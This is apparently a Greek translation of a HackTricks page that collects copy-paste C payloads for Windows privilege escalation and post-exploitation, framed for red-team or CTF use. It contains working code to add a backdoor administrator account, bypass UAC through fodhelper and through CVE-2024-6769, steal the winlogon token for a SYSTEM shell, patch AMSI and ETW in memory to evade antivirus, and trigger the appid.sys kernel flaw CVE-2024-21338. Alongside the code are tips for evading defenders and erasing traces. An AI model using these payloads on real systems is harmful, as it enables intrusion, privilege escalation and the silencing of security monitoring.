# <span class="translation-source-anchor" id="windows-c-payloads"></span>Φορτία C για Windows

{{#include ../../banners/hacktricks-training.md}}

Αυτή η σελίδα συγκεντρώνει **μικρά, αυτοτελή αποσπάσματα C** που είναι χρήσιμα για τοπική κλιμάκωση δικαιωμάτων στα Windows ή για δραστηριότητες μετά την εκμετάλλευση.  Κάθε φορτίο είναι σχεδιασμένο ώστε να είναι **εύκολο στην αντιγραφή και επικόλληση**, απαιτεί μόνο το Windows API / το περιβάλλον εκτέλεσης C και μπορεί να μεταγλωττιστεί με `i686-w64-mingw32-gcc` (x86) ή `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Αυτά τα φορτία προϋποθέτουν ότι η διεργασία διαθέτει ήδη τα ελάχιστα απαραίτητα δικαιώματα για την εκτέλεση της ενέργειας (π.χ. `SeDebugPrivilege`, `SeImpersonatePrivilege` ή περιβάλλον μεσαίου επιπέδου ακεραιότητας για παράκαμψη UAC).  Προορίζονται για **περιβάλλοντα red team ή CTF** , όπου η εκμετάλλευση μιας ευπάθειας έχει οδηγήσει σε εκτέλεση αυθαίρετου εγγενούς κώδικα.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Προσθήκη τοπικού χρήστη διαχειριστή

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Παράκαμψη UAC – Παραβίαση μητρώου μέσω του `fodhelper.exe` (μεσαία → υψηλή ακεραιότητα)
Όταν εκτελείται το αξιόπιστο δυαδικό αρχείο **`fodhelper.exe`** , αναζητά την παρακάτω διαδρομή μητρώου **χωρίς να φιλτράρει το ρήμα `DelegateExecute`**.  Τοποθετώντας την εντολή μας σε αυτό το κλειδί, ένας εισβολέας μπορεί να παρακάμψει το UAC *χωρίς* να αποθηκεύσει αρχείο στον δίσκο.<sup>[[1]](#references)</sup>

*Διαδρομή μητρώου που αναζητά το `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
Ένα ελάχιστο PoC που ανοίγει ένα παράθυρο `cmd.exe` με αυξημένα δικαιώματα:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Δοκιμάστηκε σε Windows 10 22H2 και Windows 11 23H2 (ενημερώσεις Ιουλίου 2025). Η παράκαμψη εξακολουθεί να λειτουργεί επειδή η Microsoft δεν έχει διορθώσει τον ελλείποντα έλεγχο ακεραιότητας στη διαδρομή `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Παράκαμψη UAC – Δηλητηρίαση της προσωρινής μνήμης περιβάλλοντος ενεργοποίησης (`ctfmon.exe`, CVE-2024-6769)
Η επαναχαρτογράφηση μονάδας δίσκου και η δηλητηρίαση της προσωρινής μνήμης περιβάλλοντος ενεργοποίησης εξακολουθούν να λειτουργούν σε ενημερωμένες εκδόσεις των Windows 10/11, επειδή το `ctfmon.exe` εκτελείται ως αξιόπιστη διεργασία διεπαφής χρήστη με υψηλή ακεραιότητα και φορτώνει χωρίς πρόβλημα από την πλαστοπροσωπευόμενη μονάδα δίσκου `C:` του καλούντος και επαναχρησιμοποιεί όποιες ανακατευθύνσεις DLL έχει αποθηκεύσει στην προσωρινή μνήμη το `CSRSS`. Η κατάχρηση γίνεται ως εξής: ανακατευθύνετε το `C:` σε χώρο αποθήκευσης που ελέγχει ο εισβολέας, τοποθετείτε ένα τροποποιημένο κακόβουλα `msctf.dll`, εκκινείτε το `ctfmon.exe` για να αποκτήσετε υψηλή ακεραιότητα και, στη συνέχεια, ζητάτε από το `CSRSS` να αποθηκεύσει στην προσωρινή μνήμη ένα μανιφέστο που ανακατευθύνει ένα DLL το οποίο χρησιμοποιεί ένα δυαδικό αρχείο με αυτόματη ανύψωση δικαιωμάτων (π.χ. `fodhelper.exe`) ώστε, στην επόμενη εκκίνηση, να φορτωθεί το φορτίο σας χωρίς προτροπή UAC.<sup>[[5]](#references)</sup>

Πρακτική ροή εργασίας:
1. Προετοιμάστε ένα πλαστό δέντρο καταλόγων `%SystemRoot%\System32` και αντιγράψτε το νόμιμο δυαδικό αρχείο που σκοπεύετε να παραβιάσετε (συχνά το `ctfmon.exe`).
2. Χρησιμοποιήστε το `DefineDosDevice(DDD_RAW_TARGET_PATH)` για να ανακατευθύνετε το `C:` μέσα στη διεργασία σας, διατηρώντας το `DDD_NO_BROADCAST_SYSTEM` ώστε η αλλαγή να παραμείνει τοπική.
3. Τοποθετήστε το DLL και το μανιφέστο σας στο πλαστό δέντρο, καλέστε τις `CreateActCtx/ActivateActCtx` για να εισαγάγετε το μανιφέστο στην προσωρινή μνήμη περιβάλλοντος ενεργοποίησης και, στη συνέχεια, εκκινήστε το δυαδικό αρχείο με αυτόματη ανύψωση δικαιωμάτων, ώστε να φορτώσει το ανακατευθυνόμενο DLL απευθείας στο shellcode σας.
4. Διαγράψτε την καταχώριση της προσωρινής μνήμης (`sxstrace ClearCache`) ή επανεκκινήστε το σύστημα όταν τελειώσετε, για να σβήσετε τα ίχνη του εισβολέα.

<details>
<summary>C - Βοηθητικό πρόγραμμα για πλαστή μονάδα δίσκου και δηλητηρίαση μανιφέστου (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Συμβουλή καθαρισμού: αφού αποκτήσετε SYSTEM, καλέστε το `sxstrace Trace -logfile %TEMP%\sxstrace.etl` και έπειτα το `sxstrace Parse` κατά τη δοκιμή—αν δείτε το όνομα του μανιφέστου σας στο αρχείο καταγραφής, μπορούν να το δουν και οι αμυνόμενοι, οπότε αλλάζετε διαδρομές σε κάθε εκτέλεση.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Εκκίνηση κελύφους SYSTEM μέσω αντιγραφής διακριτικού (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Αν η τρέχουσα διεργασία διαθέτει **και τα δύο** προνόμια `SeDebug` και `SeImpersonate` (κάτι συνηθισμένο για πολλούς λογαριασμούς υπηρεσίας), μπορείτε να κλέψετε το διακριτικό από το `winlogon.exe`, να το αντιγράψετε και να εκκινήσετε μια διεργασία με αυξημένα δικαιώματα:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Για μια πιο αναλυτική εξήγηση του τρόπου λειτουργίας, δείτε:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Ενημέρωση κώδικα AMSI και ETW στη μνήμη (Αποφυγή άμυνας)
Οι περισσότερες σύγχρονες μηχανές AV/EDR βασίζονται στα **AMSI** και **ETW** για την επιθεώρηση κακόβουλης συμπεριφοράς. Η έγκαιρη ενημέρωση κώδικα και των δύο διεπαφών μέσα στην τρέχουσα διεργασία αποτρέπει τη σάρωση ωφέλιμων φορτίων βάσει σεναρίων (π.χ. PowerShell, JScript).<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Η παραπάνω ενημέρωση κώδικα ισχύει μόνο για την τρέχουσα διεργασία· αν εκκινήσετε νέα διεργασία PowerShell μετά την εφαρμογή της, αυτή θα εκτελεστεί χωρίς επιθεώρηση AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Δημιουργία θυγατρικής διεργασίας ως Protected Process Light (PPL)
Ζητήστε επίπεδο προστασίας PPL για θυγατρική διεργασία κατά τη δημιουργία της, χρησιμοποιώντας τα `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Αυτό είναι τεκμηριωμένο API και θα επιτύχει μόνο αν το αρχείο εικόνας προορισμού είναι υπογεγραμμένο για την αιτούμενη κατηγορία υπογράφοντος (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Τα επίπεδα που χρησιμοποιούνται συχνότερα:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Επαληθεύστε το αποτέλεσμα με το Process Explorer/Process Hacker, ελέγχοντας τη στήλη Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Από Local Service στον πυρήνα μέσω Smart-Hash του `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
Το `appid.sys` εκθέτει ένα αντικείμενο συσκευής (`\\.\\AppID`), του οποίου το IOCTL συντήρησης smart-hash δέχεται δείκτες συναρτήσεων που παρέχονται από τον χρήστη, όταν ο καλών εκτελείται ως `LOCAL SERVICE`· η Lazarus το εκμεταλλεύεται για να απενεργοποιήσει το PPL και να φορτώσει αυθαίρετα προγράμματα οδήγησης, οπότε οι ομάδες red team θα πρέπει να έχουν έτοιμο έναυσμα για χρήση σε εργαστηριακό περιβάλλον.<sup>[[6]](#references)</sup>

Λειτουργικές σημειώσεις:
- Εξακολουθείτε να χρειάζεστε ένα διακριτικό `LOCAL SERVICE`. Κλέψτε το από το `Schedule` ή το `WdiServiceHost` χρησιμοποιώντας το `SeImpersonatePrivilege` και, στη συνέχεια, κάντε πλαστοπροσωπία πριν αποκτήσετε πρόσβαση στη συσκευή, ώστε να περάσουν οι έλεγχοι ACL.
- Το IOCTL `0x22A018` αναμένει μια δομή που περιέχει δύο δείκτες επανάκλησης (μήκος ερωτήματος + συνάρτηση ανάγνωσης). Κατευθύνετε και τους δύο σε στελέχη λειτουργίας χρήστη που δημιουργούν αλλοίωση διακριτικού ή αντιστοιχίζουν πρωτόγονα ring-0, αλλά διατηρήστε τα buffer RWX ώστε το KernelPatchGuard να μην προκαλέσει κατάρρευση στη μέση της αλυσίδας.
- Μετά την επιτυχία, τερματίστε την πλαστοπροσωπία και επαναφέρετε τη λαβή συσκευής· οι αμυνόμενοι αναζητούν πλέον απροσδόκητες λαβές `Device\\AppID`, γι’ αυτό κλείστε την αμέσως μόλις αποκτήσετε τα προνόμια.

<details>
<summary>C - Σκελετός σκανδάλης για κατάχρηση του smart-hash του `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Ελάχιστες προσαρμογές για μια οπλοποιημένη έκδοση: αντιστοιχίστε μια ενότητα RWX με το `VirtualAlloc`, αντιγράψτε εκεί το στέλεχος αντιγραφής διακριτικού, ορίστε `KernelThunk = section` και, μόλις επιστρέψει το `DeviceIoControl`, θα πρέπει να έχετε δικαιώματα SYSTEM ακόμη και υπό PPL.

---

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Πρώτη καταχώριση: Καλωσόρισμα και παράκαμψη UAC χωρίς αρχεία (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Παράκαμψη AMSI με τροποποίηση μνήμης](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – ελάχιστος εκκινητής διεργασιών PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Συνάρτηση UpdateProcThreadAttribute (εφαρμογές Win32) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Νέα αλυσίδα exploit παρακάμπτει το UAC των Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus και το rootkit FudModule: Πέρα από το BYOVD με ένα zero-day από διαχειριστή σε πυρήνα](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
